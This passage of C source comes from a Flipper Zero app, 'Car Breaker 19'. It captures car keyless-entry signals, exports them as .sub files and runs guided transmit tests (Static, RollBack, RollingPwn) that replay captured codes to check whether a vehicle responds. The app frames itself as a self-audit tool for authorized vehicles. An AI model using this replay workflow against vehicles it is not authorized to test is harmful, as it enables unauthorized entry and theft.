    dialog_ex_set_text(app->audit_dialog, text, 64, 24, AlignCenter, AlignTop);
}

static void car_breaker_audit_next_replay_or_finish(CarBreakerApp* app) {
    CarBreakerAuditState* audit = app->audit;

    if(app->audit_test != CarBreakerAuditTestRollingPwn ||
       audit->replay_done >= audit->replay_count) {
        // Static and RollBack ask once after their (single or burst) send;
        // RollingPwn asks after every code until one is accepted
        car_breaker_audit_set_verdict(app, CarBreakerAuditVerdictNotDetected);
        return;
    }

    // RollingPwn: more unused codes remain
    app->audit_step = CarBreakerAuditStepTxConfirm;
}

static void car_breaker_audit_dialog_callback(DialogExResult result, void* context) {
    CarBreakerApp* app = context;
    CarBreakerAuditState* audit = app->audit;

    if(!car_breaker_is_key_debounced(app)) return;

    switch(app->audit_step) {
    case CarBreakerAuditStepAuth:
        if(result == DialogExResultCenter) {
            app->audit_step = CarBreakerAuditStepBrief;
        } else if(result == DialogExResultLeft || result == DialogExResultRight) {
            car_breaker_audit_set_verdict(app, CarBreakerAuditVerdictAborted);
        }
        break;

    case CarBreakerAuditStepBrief:
        if(result == DialogExResultCenter) {
            app->audit_step = CarBreakerAuditStepCapture;
            furi_mutex_acquire(app->lock, FuriWaitForever);
            car_breaker_audit_set_active(audit, true);
            furi_mutex_release(app->lock);
            car_breaker_start_capture(app);
        } else if(result == DialogExResultLeft) {
            car_breaker_safe_switch_view(app, CarBreakerViewAuditSelect);
            return;
        }
        break;

    case CarBreakerAuditStepCapture: {
        furi_mutex_acquire(app->lock, FuriWaitForever);
        uint16_t have = car_breaker_audit_capture_count(audit);
        furi_mutex_release(app->lock);
        if(result == DialogExResultCenter && have >= audit->min_frames) {
            car_breaker_audit_finish_capture(app);
        } else if(result == DialogExResultLeft) {
            car_breaker_stop_capture(app);
            car_breaker_audit_set_verdict(app, CarBreakerAuditVerdictAborted);
        }
        break;
    }

    case CarBreakerAuditStepPrepare:
        if(result == DialogExResultCenter) {
            app->audit_step = CarBreakerAuditStepTxConfirm;
        } else if(result == DialogExResultLeft) {
            car_breaker_audit_set_verdict(app, CarBreakerAuditVerdictAborted);
        }
        break;

    case CarBreakerAuditStepTxConfirm:
        if(result == DialogExResultCenter) {
            app->audit_step = CarBreakerAuditStepTxRunning;
            car_breaker_audit_render(app);
            car_breaker_audit_run_tx_step(app);
            if(!audit->last_tx_ok) {
                car_breaker_audit_set_verdict(app, CarBreakerAuditVerdictInconclusive);
                notification_message(app->notifications, &sequence_error);
            } else {
                app->audit_step = CarBreakerAuditStepObserve;
            }
        } else if(result == DialogExResultLeft) {
            car_breaker_audit_set_verdict(app, CarBreakerAuditVerdictAborted);
        }
        break;

    case CarBreakerAuditStepTxRunning:
        break;

    case CarBreakerAuditStepObserve:
        if(result == DialogExResultRight) {
            notification_message(app->notifications, &sequence_success);
            car_breaker_audit_set_verdict(app, CarBreakerAuditVerdictVulnerable);
        } else if(result == DialogExResultLeft) {
            car_breaker_audit_next_replay_or_finish(app);
        }
        break;

    case CarBreakerAuditStepVerdict:
        if(result == DialogExResultCenter || result == DialogExResultLeft) {
            car_breaker_safe_switch_view(app, CarBreakerViewMenu);
            return;
        }
        break;
    }

    if(app->active_view == CarBreakerViewAudit) {
        car_breaker_audit_render(app);
    }
}

static uint32_t car_breaker_audit_previous_callback(void* context) {
    CarBreakerApp* app = context;
    if(app->audit_step == CarBreakerAuditStepCapture) {
        car_breaker_stop_capture(app);
    }
    if(app->audit_step != CarBreakerAuditStepAuth && app->audit_step != CarBreakerAuditStepVerdict) {
        car_breaker_audit_set_verdict(app, CarBreakerAuditVerdictAborted);
    }
    return CarBreakerViewMenu;
}

static void car_breaker_audit_menu_callback(void* context, uint32_t index) {
    CarBreakerApp* app = context;
    if(index >= CarBreakerAuditTestCount) return;
    if(!car_breaker_is_key_debounced(app)) return;

    app->audit_test = (CarBreakerAuditTest)index;
    car_breaker_audit_begin(app->audit, app->audit_test);

    uint32_t epoch = furi_hal_rtc_get_timestamp();
    furi_mutex_acquire(app->lock, FuriWaitForever);
    car_breaker_audit_log(app->audit, "Car Breaker 19 Guided Audit");
    car_breaker_audit_log(app->audit, "Test: %s", car_breaker_audit_test_name(app->audit_test));
    car_breaker_audit_log(app->audit, "Started: %lu", epoch);
    car_breaker_audit_log(
        app->audit,
        "Region: %s, Profile: %s",
        car_breaker_region_names[app->selected_region],
        car_breaker_profile_names[app->selected_profile]);
    furi_mutex_release(app->lock);

    app->audit_step = CarBreakerAuditStepAuth;
    car_breaker_audit_render(app);
    car_breaker_safe_switch_view(app, CarBreakerViewAudit);
}

static uint32_t car_breaker_audit_select_previous_callback(void* context) {
    CarBreakerApp* app = context;
    // Leaving test selection without choosing aborts nothing yet
    UNUSED(app);
    return CarBreakerViewMenu;
}

static void car_breaker_known_menu_callback(void* context, uint32_t index) {
    CarBreakerApp* app = context;
    if(!car_breaker_is_key_debounced(app)) return;

    const CarBreakerKnownIssue* issue = car_breaker_audit_known_issue(index);
    if(!issue) return;

    app->known_dialog_is_export = false;
    dialog_ex_set_header(app->known_dialog, issue->brand, 64, 2, AlignCenter, AlignTop);
    char text[192];
    snprintf(text, sizeof(text), "%s\n\n%s\n\nSource: arXiv 2505.02713", issue->issue, issue->detail);
    dialog_ex_set_text(app->known_dialog, text, 64, 20, AlignCenter, AlignTop);
    dialog_ex_set_center_button_text(app->known_dialog, "Back");
    dialog_ex_set_left_button_text(app->known_dialog, NULL);
    dialog_ex_set_right_button_text(app->known_dialog, NULL);
    car_breaker_safe_switch_view(app, CarBreakerViewKnownDetail);
}

static uint32_t car_breaker_known_list_previous_callback(void* context) {
    CarBreakerApp* app = context;
    UNUSED(app);
    return CarBreakerViewMenu;
}

static uint32_t car_breaker_known_detail_previous_callback(void* context) {
    CarBreakerApp* app = context;
    return app->known_dialog_is_export ? CarBreakerViewMenu : CarBreakerViewKnown;
}

static void car_breaker_known_dialog_callback(DialogExResult result, void* context) {
    CarBreakerApp* app = context;
    if(!car_breaker_is_key_debounced(app)) return;
    if(result == DialogExResultCenter) {
        car_breaker_safe_switch_view(
            app, app->known_dialog_is_export ? CarBreakerViewMenu : CarBreakerViewKnown);
    }
}

/** Write every retained frame as a stock-compatible .sub file. */
static void car_breaker_export_session(CarBreakerApp* app) {
    uint16_t total = car_breaker_audit_retained_total(NULL);
    uint32_t epoch = furi_hal_rtc_get_timestamp();
    uint16_t exported = 0;

    Storage* storage = furi_record_open(RECORD_STORAGE);
    storage_common_mkdir(storage, CAR_BREAKER_AUDIT_DIR);
    furi_record_close(RECORD_STORAGE);

    for(uint16_t k = 0; k < total; k++) {
        const CarBreakerAuditFrame* frame = car_breaker_audit_retained_frame(k);
        if(!frame) continue;

        uint8_t preset_idx = (frame->preset_index < CAR_BREAKER_PRESETS_COUNT) ?
                                 frame->preset_index :
                                 app->current_preset_index;
        const CarBreakerPreset* preset = &car_breaker_presets[preset_idx];
        char path[96];
        snprintf(
            path,
            sizeof(path),
            "%s/frame_%u_%lu.sub",
            CAR_BREAKER_AUDIT_DIR,
            k,
            (unsigned long)epoch);
        if(car_breaker_audit_export_sub(
               frame, preset->frequency, preset->regs, preset->regs_size, path)) {
            exported++;
        }
    }

    app->known_dialog_is_export = true;
    char text[160];
    snprintf(
        text,
        sizeof(text),
        "%u of %u frame(s)\nwritten to\n" CAR_BREAKER_AUDIT_DIR,
        exported,
        total);
    dialog_ex_set_header(app->known_dialog, "Export Session", 64, 2, AlignCenter, AlignTop);
    dialog_ex_set_text(app->known_dialog, text, 64, 24, AlignCenter, AlignTop);
    dialog_ex_set_center_button_text(app->known_dialog, "Back");
    dialog_ex_set_left_button_text(app->known_dialog, NULL);
    dialog_ex_set_right_button_text(app->known_dialog, NULL);
    car_breaker_safe_switch_view(app, CarBreakerViewKnownDetail);
}


static void car_breaker_capture_callback(DialogExResult result, void* context) {
    CarBreakerApp* app = context;
    if(result == DialogExResultCenter) {
        // Stop button pressed
        car_breaker_stop_capture(app);
        // Reset session for next scan
        furi_mutex_acquire(app->lock, FuriWaitForever);
        car_breaker_reset_session_locked(app);
        furi_mutex_release(app->lock);
        car_breaker_safe_switch_view(app, CarBreakerViewMenu);
    }
}

static uint32_t car_breaker_capture_back_callback(void* context) {
    CarBreakerApp* app = context;
    car_breaker_stop_capture(app);
    // Reset session for next scan
    furi_mutex_acquire(app->lock, FuriWaitForever);
    car_breaker_reset_session_locked(app);
    furi_mutex_release(app->lock);
    return CarBreakerViewMenu;
}


static uint32_t car_breaker_splash_previous_callback(void* context) {
    UNUSED(context);
    return CarBreakerViewSplash;
}

static uint32_t car_breaker_menu_previous_callback(void* context) {
    UNUSED(context);
    return VIEW_NONE;
}

static uint32_t car_breaker_view_previous_callback(void* context) {
    UNUSED(context);
    return CarBreakerViewMenu;
}

static void car_breaker_splash_callback(DialogExResult result, void* context) {
    CarBreakerApp* app = context;
    UNUSED(result);
    car_breaker_safe_switch_view(app, CarBreakerViewMenu);
}

static void car_breaker_submenu_callback(void* context, uint32_t index) {
    CarBreakerApp* app = context;

    if(!car_breaker_is_key_debounced(app)) return;

    switch(index) {
    case CarBreakerMenuStart:
        app->pending_capture = true;
        app->pending_audit = false;
        car_breaker_show_region_menu(app);
        break;
    case CarBreakerMenuGuidedAudit:
        if(!app->selection_ready) {
            app->pending_capture = false;
            app->pending_audit = true;
            car_breaker_show_region_menu(app);
        } else {
            car_breaker_safe_switch_view(app, CarBreakerViewAuditSelect);
        }
        break;
    case CarBreakerMenuKnownIssues:
        car_breaker_safe_switch_view(app, CarBreakerViewKnown);
        break;
    case CarBreakerMenuExportSession:
        car_breaker_export_session(app);
        break;
    case CarBreakerMenuAbout:
        car_breaker_safe_switch_view(app, CarBreakerViewAbout);
        break;
    default:
        break;
    }
}

static CarBreakerApp* car_breaker_alloc(void) {
    CarBreakerApp* app = malloc(sizeof(CarBreakerApp));
    memset(app, 0, sizeof(CarBreakerApp));

    app->lock = furi_mutex_alloc(FuriMutexTypeNormal);
    app->worker = subghz_worker_alloc();
    app->audit = car_breaker_audit_alloc();
    app->audit_step = CarBreakerAuditStepAuth;
    app->audit_test = CarBreakerAuditTestStaticCode;
    snprintf(app->status_message, sizeof(app->status_message), "Ready");
    app->selected_region = CarBreakerRegionUSA;
    app->selected_profile = CarBreakerProfileHondaModern;
    app->current_preset_index =
        car_breaker_select_preset_index(app->selected_region, app->selected_profile);
    app->selection_ready = false;
    app->pending_capture = false;
    app->pending_audit = false;
    app->known_dialog_is_export = false;
    app->radio_initialized = false;

    app->gui = furi_record_open(RECORD_GUI);
    app->notifications = furi_record_open(RECORD_NOTIFICATION);

    app->view_dispatcher = view_dispatcher_alloc();
    view_dispatcher_set_event_callback_context(app->view_dispatcher, app);
    view_dispatcher_set_custom_event_callback(
        app->view_dispatcher, car_breaker_custom_event_callback);
    view_dispatcher_attach_to_gui(app->view_dispatcher, app->gui, ViewDispatcherTypeFullscreen);

    // Splash dialog
    app->splash_dialog = dialog_ex_alloc();
    dialog_ex_set_header(app->splash_dialog, "Car Breaker 19", 64, 3, AlignCenter, AlignTop);
    dialog_ex_set_text(
        app->splash_dialog,
        "Passive RKE analysis +\nguided self-audit tests\n(own/authorized vehicles\nonly).",
        64,
        32,
        AlignCenter,
        AlignCenter);
    dialog_ex_set_center_button_text(app->splash_dialog, "Continue");
    dialog_ex_set_context(app->splash_dialog, app);
    dialog_ex_set_result_callback(app->splash_dialog, car_breaker_splash_callback);
    view_set_previous_callback(dialog_ex_get_view(app->splash_dialog), car_breaker_splash_previous_callback);
    view_dispatcher_add_view(
        app->view_dispatcher, CarBreakerViewSplash, dialog_ex_get_view(app->splash_dialog));

    app->submenu = submenu_alloc();
    submenu_set_header(app->submenu, "Car Breaker 19");
    submenu_add_item(
        app->submenu, "Start Capture", CarBreakerMenuStart, car_breaker_submenu_callback, app);
    submenu_add_item(
        app->submenu, "Guided Audit (TX)", CarBreakerMenuGuidedAudit, car_breaker_submenu_callback, app);
    submenu_add_item(
        app->submenu, "Known Issues", CarBreakerMenuKnownIssues, car_breaker_submenu_callback, app);
    submenu_add_item(
        app->submenu, "Export Session", CarBreakerMenuExportSession, car_breaker_submenu_callback, app);
    submenu_add_item(
        app->submenu, "About", CarBreakerMenuAbout, car_breaker_submenu_callback, app);
    view_set_previous_callback(submenu_get_view(app->submenu), car_breaker_menu_previous_callback);
    view_dispatcher_add_view(
        app->view_dispatcher, CarBreakerViewMenu, submenu_get_view(app->submenu));

    app->region_menu = submenu_alloc();
    submenu_set_header(app->region_menu, "Region / Band");
    for(uint32_t i = 0; i < COUNT_OF(car_breaker_region_names); i++) {
        submenu_add_item(
            app->region_menu,
            car_breaker_region_names[i],
            i,
            car_breaker_region_menu_callback,
            app);
    }
    view_set_previous_callback(
        submenu_get_view(app->region_menu), car_breaker_region_previous_callback);
    view_dispatcher_add_view(
        app->view_dispatcher, CarBreakerViewRegionSelect, submenu_get_view(app->region_menu));

    app->profile_menu = submenu_alloc();
    submenu_set_header(app->profile_menu, "Manufacturer Profile");
    for(uint32_t i = 0; i < COUNT_OF(car_breaker_profile_names); i++) {
        submenu_add_item(
            app->profile_menu,
            car_breaker_profile_names[i],
            i,
            car_breaker_profile_menu_callback,
            app);
    }
    view_set_previous_callback(
        submenu_get_view(app->profile_menu), car_breaker_profile_previous_callback);
    view_dispatcher_add_view(
        app->view_dispatcher, CarBreakerViewProfileSelect, submenu_get_view(app->profile_menu));

    // Capture dialog
    app->capture_dialog = dialog_ex_alloc();
    dialog_ex_set_header(app->capture_dialog, "Scanning...", 64, 10, AlignCenter, AlignTop);
    dialog_ex_set_text(app->capture_dialog, "Waiting for signal...", 64, 32, AlignCenter, AlignCenter);
    dialog_ex_set_center_button_text(app->capture_dialog, "Stop");
    dialog_ex_set_context(app->capture_dialog, app);
    dialog_ex_set_result_callback(app->capture_dialog, car_breaker_capture_callback);
    view_set_previous_callback(dialog_ex_get_view(app->capture_dialog), car_breaker_capture_back_callback);
    view_dispatcher_add_view(
        app->view_dispatcher, CarBreakerViewCapture, dialog_ex_get_view(app->capture_dialog));

    // Guided audit test selection
    app->audit_menu = submenu_alloc();
    submenu_set_header(app->audit_menu, "Guided Audit");
    for(uint32_t i = 0; i < CarBreakerAuditTestCount; i++) {
        submenu_add_item(
            app->audit_menu,
            car_breaker_audit_test_name((CarBreakerAuditTest)i),
            i,
            car_breaker_audit_menu_callback,
            app);
    }
    view_set_previous_callback(submenu_get_view(app->audit_menu), car_breaker_audit_select_previous_callback);
    view_dispatcher_add_view(
        app->view_dispatcher, CarBreakerViewAuditSelect, submenu_get_view(app->audit_menu));

    // Guided audit flow dialog
    app->audit_dialog = dialog_ex_alloc();
    dialog_ex_set_context(app->audit_dialog, app);
    dialog_ex_set_result_callback(app->audit_dialog, car_breaker_audit_dialog_callback);
    view_set_previous_callback(dialog_ex_get_view(app->audit_dialog), car_breaker_audit_previous_callback);
    view_dispatcher_add_view(
        app->view_dispatcher, CarBreakerViewAudit, dialog_ex_get_view(app->audit_dialog));

    // Known issues list and detail
    app->known_menu = submenu_alloc();
    submenu_set_header(app->known_menu, "Documented RKE Issues");
    for(uint8_t i = 0; i < car_breaker_audit_known_issue_count(); i++) {
        const CarBreakerKnownIssue* issue = car_breaker_audit_known_issue(i);
        submenu_add_item(app->known_menu, issue->brand, i, car_breaker_known_menu_callback, app);
    }
    view_set_previous_callback(submenu_get_view(app->known_menu), car_breaker_known_list_previous_callback);
    view_dispatcher_add_view(
        app->view_dispatcher, CarBreakerViewKnown, submenu_get_view(app->known_menu));

    app->known_dialog = dialog_ex_alloc();
    dialog_ex_set_context(app->known_dialog, app);
    dialog_ex_set_result_callback(app->known_dialog, car_breaker_known_dialog_callback);
    view_set_previous_callback(dialog_ex_get_view(app->known_dialog), car_breaker_known_detail_previous_callback);
    view_dispatcher_add_view(
        app->view_dispatcher, CarBreakerViewKnownDetail, dialog_ex_get_view(app->known_dialog));

    app->about_view = car_breaker19_scene_about_alloc();
    view_set_previous_callback(app->about_view, car_breaker_view_previous_callback);
    view_dispatcher_add_view(app->view_dispatcher, CarBreakerViewAbout, app->about_view);

    return app;
}

static void car_breaker_free(CarBreakerApp* app) {
    if(!app) return;

    // Stop and free timer first so no further custom events can be queued
    if(app->ui_timer) {
        furi_timer_stop(app->ui_timer);
        furi_timer_free(app->ui_timer);
        app->ui_timer = NULL;
    }

    car_breaker_stop_capture(app);

    if(app->radio_initialized) {
        furi_hal_subghz_idle();
        furi_hal_subghz_sleep();
        app->radio_initialized = false;
    }

    view_dispatcher_remove_view(app->view_dispatcher, CarBreakerViewKnownDetail);
    dialog_ex_free(app->known_dialog);

    view_dispatcher_remove_view(app->view_dispatcher, CarBreakerViewKnown);
    submenu_free(app->known_menu);

    view_dispatcher_remove_view(app->view_dispatcher, CarBreakerViewAudit);
    dialog_ex_free(app->audit_dialog);

    view_dispatcher_remove_view(app->view_dispatcher, CarBreakerViewAuditSelect);
    submenu_free(app->audit_menu);

    car_breaker_audit_free(app->audit);

    view_dispatcher_remove_view(app->view_dispatcher, CarBreakerViewAbout);
    car_breaker19_scene_about_free(app->about_view);

    view_dispatcher_remove_view(app->view_dispatcher, CarBreakerViewCapture);
    dialog_ex_free(app->capture_dialog);

    view_dispatcher_remove_view(app->view_dispatcher, CarBreakerViewProfileSelect);
    submenu_free(app->profile_menu);

    view_dispatcher_remove_view(app->view_dispatcher, CarBreakerViewRegionSelect);
    submenu_free(app->region_menu);

    view_dispatcher_remove_view(app->view_dispatcher, CarBreakerViewMenu);
    submenu_free(app->submenu);

    view_dispatcher_remove_view(app->view_dispatcher, CarBreakerViewSplash);
    dialog_ex_free(app->splash_dialog);

    view_dispatcher_free(app->view_dispatcher);
    furi_record_close(RECORD_GUI);
    furi_record_close(RECORD_NOTIFICATION);

    subghz_worker_free(app->worker);
    furi_mutex_free(app->lock);

    free(app);
}

static void car_breaker_run(CarBreakerApp* app) {
    car_breaker_safe_switch_view(app, CarBreakerViewSplash);
    view_dispatcher_run(app->view_dispatcher);
}

int32_t car_breaker19_app(void* arg) {
    UNUSED(arg);
    CarBreakerApp* app = car_breaker_alloc();
    car_breaker_run(app);
    car_breaker_free(app);
    return 0;
}
